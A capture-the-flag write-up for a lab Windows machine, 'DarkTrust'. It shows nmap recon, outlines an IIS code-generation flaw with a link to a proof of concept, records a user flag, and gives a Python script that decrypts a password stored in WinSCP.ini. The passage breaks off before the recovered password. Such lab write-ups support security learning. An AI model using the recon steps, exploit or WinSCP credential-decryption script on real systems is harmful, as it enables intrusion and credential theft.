# DarkTrust

## Recon

```
ananthreddy@ananth-macbook Downloads % nmap -sV darktrust.htb
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-11 21:19 +0530
Nmap scan report for darktrust.htb (10.129.7.180)
Host is up (0.31s latency).
Not shown: 998 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
443/tcp  open  ssl/https?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

### 443 - https

<img width="1470" height="837" alt="Screenshot 2026-12-11 at 21 33 15" src="https://github.com/user-attachments/assets/c39150e2-dd37-4764-b8a4-2b73a9d982d4" />

static website describing with no hidden directories or sub domains. no interactive fields like search field or site navigation options.

**response headers**

<img width="829" height="224" alt="Screenshot 2026-12-11 at 21 41 48" src="https://github.com/user-attachments/assets/0f80e203-928d-4a18-8bc2-6a9ca5cf89fb" />

<h4>x-powered-by: ASP.NET</h4>

**What is ASP.NET ?**

ASP - Active Server Pages

.NET - framework for creating dynamic web pages on windows. **Framework** is like a abstraction layer that handles our http requests
dynamically.

for example, if we build a LAMP stack website, we will be writing code for every logic like authorization but we can use framework that
contains pre written code that helps us to implement authorization with a single line of code using some function.

<img width="486" height="303" alt="Screenshot 2026-12-12 at 11 08 46" src="https://github.com/user-attachments/assets/9b2b0caa-ea38-4997-942d-56298e40c382" />

### NemesIIS  (CVE - 2026 - 142748)

**IIS - windows based Webserver.**

VBCodeGenerator, generates ```.vb``` files, files created from ```.aspx``` files so that the compiler will understand. compiler cannot understand ```.aspx``` files to create runtime ```.dll``` files after compiling.

VBCodeGenerator writes the destination of the file that it should store that ```.vb``` file.This is a user controlled field, attacker can
control these with http request that he send to the server.

<h6>POC</h6>

https://github.com/cleverg0d/NemesIIS-CVE-2026-142748/tree/main

<img width="494" height="123" alt="Screenshot 2026-12-12 at 11 52 11" src="https://github.com/user-attachments/assets/f9dc95bb-5fd3-420f-98e7-0861dced3f61" />

user :: svc_web

in /svc_web/Desktop/user.txt 

## User flag ::
```
fc5fe39506801086d51a4d2e3c51a564
```

<h6>C:\Program Files\WinSCP</h6>

in the directory C:\Program Files\WinSCP\winSCP.ini 

<img width="915" height="590" alt="Screenshot 2026-12-12 at 16 02 55" src="https://github.com/user-attachments/assets/5724cd28-2580-47f0-8209-e2f0008a0114" />


password reversing script ::(WinSCP algorithm)
```
def decrypt(bData):
    return ~(bData ^ 0xA3) % 256

def decryptWinSCP(hexPassword, sHostname, sUsername):
    bPassword = bytes.fromhex(hexPassword)
    
    # Check version and get length
    if decrypt(bPassword[0]) == 0xFF: 
        bPassword = bPassword[1:]
        iLen = decrypt(bPassword[1])
    else: 
        iLen = decrypt(bPassword[0])
        iOffset = decrypt(bPassword[2])
        bPassword = bPassword[3 + iOffset:]
    
    # Decrypt all bytes to characters
    sResult = ''
    for bChar in bPassword:
        sResult += chr(decrypt(bChar))
    
    sResult = sResult[:iLen] # Cut off at the known length
    
    # Remove Hostname and Username from the start
    if (sUsername.lower() + sHostname.lower()) in sResult.lower():
        return sResult[len(sHostname) + len(sUsername):]
    else:
        return sResult

# Your values
hex_str = "A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53"
print(decryptWinSCP(hex_str, "dc.darktrust.htb", "sarah"))
```

creds ::
```
username :: Sarah 
Password :: 
